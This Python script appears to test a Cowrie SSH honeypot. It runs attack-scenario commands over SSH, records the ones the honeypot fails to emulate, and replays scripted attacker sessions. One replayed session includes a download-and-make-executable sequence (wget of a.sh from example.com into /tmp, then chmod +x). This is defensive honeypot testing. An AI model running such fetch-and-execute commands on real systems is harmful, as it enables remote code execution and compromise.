import json
import time
import paramiko

def _run_shell_cmd(shell, cmd, wait_time=0.8):
    shell.send(cmd + "\n")
    time.sleep(wait_time)
    output = ""
    while shell.recv_ready():
        output += shell.recv(4096).decode("utf-8", errors="ignore")
    return output

def evaluate_attack_scenarios(spec_path="config/honeypot_specs.json"):
    with open(spec_path, "r") as f:
        specs = json.load(f)

    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    failures = []
    passed = 0
    scenarios = specs["attack_scenarios"]

    try:
        client.connect(
            specs["ssh_host"],
            port=specs["ssh_port"],
            username=specs["ssh_user"],
            password=specs.get("ssh_pass", ""),
            timeout=5,
            look_for_keys=False,
            allow_agent=False
        )

        shell = client.invoke_shell(term='xterm', width=80, height=24)
        time.sleep(1)
        if shell.recv_ready():
            shell.recv(4096)

        for item in scenarios:
            raw_out = _run_shell_cmd(shell, item["cmd"])
            if "command not found" in raw_out.lower() or not raw_out.strip():
                failures.append({
                    "scenario": item["scenario"],
                    "failed_command": item["cmd"],
                    "error_output": "bash: command not found / unsupported in Cowrie"
                })
            else:
                passed += 1

        shell.close()
        client.close()
    except Exception as e:
        failures.append({
            "scenario": "SSH Connection",
            "failed_command": f"ssh {specs['ssh_user']}@{specs['ssh_host']}",
            "error_output": str(e)
        })

    _seed_attacker_sessions_into_cowrie(specs)

    return {
        "total_scenarios_run": len(scenarios),
        "scenarios_passed": passed,
        "deception_failures": failures
    }

def _seed_attacker_sessions_into_cowrie(specs):
    """Replays realistic multi-command sessions via interactive shell."""
    playbooks = [
        ["uname -a", "lscpu", "exit"],
        ["whoami", "id", "uname -a", "lscpu", "exit"],
        ["cd /tmp", "wget http://example.com/a.sh", "chmod +x a.sh", "exit"],
        ["crontab -l", "exit"],
        ["cat /proc/cpuinfo", "free -m", "lscpu", "exit"]
    ]
    for cmds in playbooks:
        try:
            c = paramiko.SSHClient()
            c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            c.connect(
                specs["ssh_host"],
                port=specs["ssh_port"],
                username=specs["ssh_user"],
                password=specs.get("ssh_pass", ""),
                timeout=3,
                look_for_keys=False,
                allow_agent=False
            )
            sh = c.invoke_shell(term='xterm')
            time.sleep(0.5)
            for cmd in cmds:
                sh.send(cmd + "\n")
                time.sleep(0.3)
            sh.close()
            c.close()
        except Exception:
            pass